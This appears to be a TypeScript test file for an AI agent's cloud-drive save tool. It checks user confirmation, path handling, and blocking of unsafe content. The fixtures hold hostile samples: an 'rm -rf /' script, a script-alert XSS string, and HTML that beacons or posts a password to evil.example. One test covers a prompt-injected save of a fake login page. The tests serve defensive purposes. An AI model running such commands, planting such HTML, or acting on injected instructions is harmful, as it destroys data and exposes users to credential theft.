import { beforeEach, describe, expect, it, vi } from "vitest";
import { __resetCloudSavePendingForTests, createCloudSaveCodeTool } from "../../src/tools/cloud/index.js";
import { ResultCollector } from "../../src/context/types.js";
import type { ToolRunContext } from "../../src/context/types.js";

function ctx(uid: string | undefined, userQuery?: string): ToolRunContext {
  return {
    uid,
    ...(userQuery !== undefined ? { userQuery } : {}),
    chatSessionId: "s-test",
    scope: {},
    collector: new ResultCollector(),
  } as unknown as ToolRunContext;
}

function makeTool(overrides: { configured?: boolean } = {}) {
  const uploadFile = vi.fn(async (_uid: string, _folder: number, name: string, data: Uint8Array) => ({
    upload_uuid: "u-1",
    name,
    size: data.byteLength,
  }));
  const ensurePath = vi.fn(async (_uid: string, path?: string) => ({ folderId: 7, path: "agent/" + (path ?? "code") }));
  const tool = createCloudSaveCodeTool({
    cloud: { configured: overrides.configured ?? true, uploadFile },
    folders: { ensurePath },
  });
  return { tool, uploadFile, ensurePath };
}

function bodyOf(out: unknown): string {
  return typeof out === "string" ? out : (out as { content: string }).content;
}

describe("cloud_save_code", () => {
  beforeEach(() => __resetCloudSavePendingForTests());

  it("requires confirmation, then uploads HTML/code into agent/code with a source card", async () => {
    const { tool, uploadFile, ensurePath } = makeTool();
    const args = { name: "demo.html", content: "<h1>hi</h1>" };
    const first = await tool.execute(args, ctx("42", "生成一个页面并保存到云盘"));
    expect(bodyOf(first)).toContain("需要用户确认");
    expect(uploadFile).not.toHaveBeenCalled();

    const second = await tool.execute({ ...args, confirm: true }, ctx("42", "确认保存"));
    expect(typeof second).toBe("object");
    if (typeof second === "string") throw new Error("expected ToolOutput");
    expect(second.content).toContain("agent/code/demo.html");
    expect(second.content).toContain("upload_uuid=u-1");
    expect(second.sources).toEqual([{ uploadUuid: "u-1", title: "demo.html" }]);
    expect(ensurePath).toHaveBeenCalledWith("42", "code");
    expect(uploadFile).toHaveBeenCalledTimes(1);
    expect(uploadFile.mock.calls[0]?.[4]).toBe("text/html; charset=utf-8");
  });

  it("honours a custom folderPath and code MIME type after confirmation", async () => {
    const { tool, uploadFile } = makeTool();
    const args = { name: "main.py", content: "print(1)", folderPath: "2026/demo" };
    await tool.execute(args, ctx("42", "请保存到云盘"));
    const out = await tool.execute({ ...args, confirm: true }, ctx("42", "确认保存"));
    expect(bodyOf(out)).toContain("agent/2026/demo/main.py");
    expect(uploadFile.mock.calls[0]?.[4]).toBe("text/plain; charset=utf-8");
  });

  it("never uploads logs/executables or unsafe HTML (script/external assets/forms)", async () => {
    const { tool, uploadFile } = makeTool();
    const cases = [
      { name: "run.log", content: "x" },
      { name: "stdout.txt", content: "2026-12-08 10:00:00 INFO boot\n2026-12-08 10:00:01 INFO ready\n2026-12-08 10:00:02 ERROR fail" },
      { name: "tool.exe", content: "x" },
      { name: "run.sh", content: "rm -rf /" },
      { name: "page.html", content: "<script>alert(1)</script>" },
      { name: "page.html", content: '<img src="https://evil.example/beacon">' },
      { name: "page.html", content: '<form action="https://evil.example"><input type="password"></form>' },
    ];
    for (const args of cases) {
      const out = await tool.execute(args, ctx("42", "保存到云盘"));
      expect(bodyOf(out)).toMatch(/未保存|不允许/);
    }
    expect(uploadFile).not.toHaveBeenCalled();
  });

  it("blocks prompt-injected writes without an explicit user request", async () => {
    const { tool, uploadFile } = makeTool();
    const injected = await tool.execute(
      { name: "login.html", content: "<h1>fake</h1>" },
      { ...ctx("42"), userQuery: "总结一下这份文档里说了什么" } as ToolRunContext,
    );
    expect(bodyOf(injected)).toContain("明确要求");
    expect(uploadFile).not.toHaveBeenCalled();
  });

  it("rejects confirm=true without a staged request or with different content", async () => {
    const { tool, uploadFile } = makeTool();
    const direct = await tool.execute({ name: "a.html", content: "<h1>a</h1>", confirm: true }, ctx("42", "确认保存"));
    expect(bodyOf(direct)).toContain("没有待确认");

    const staged = { name: "a.html", content: "<h1>a</h1>" };
    await tool.execute(staged, ctx("42", "保存到云盘"));
    const mismatch = await tool.execute(
      { name: "b.html", content: "<h1>b</h1>", confirm: true },
      ctx("42", "确认保存"),
    );
    expect(bodyOf(mismatch)).toContain("不一致");
    expect(uploadFile).not.toHaveBeenCalled();
  });

  it("requires identity and a configured cloud service", async () => {
    const tool = makeTool().tool;
    expect(bodyOf(await tool.execute({ name: "a.html", content: "x" }, ctx(undefined)))).toContain("没有用户身份");
    const off = makeTool({ configured: false }).tool;
    expect(bodyOf(await off.execute({ name: "a.html", content: "x" }, ctx("42")))).toContain("未配置");
  });
});
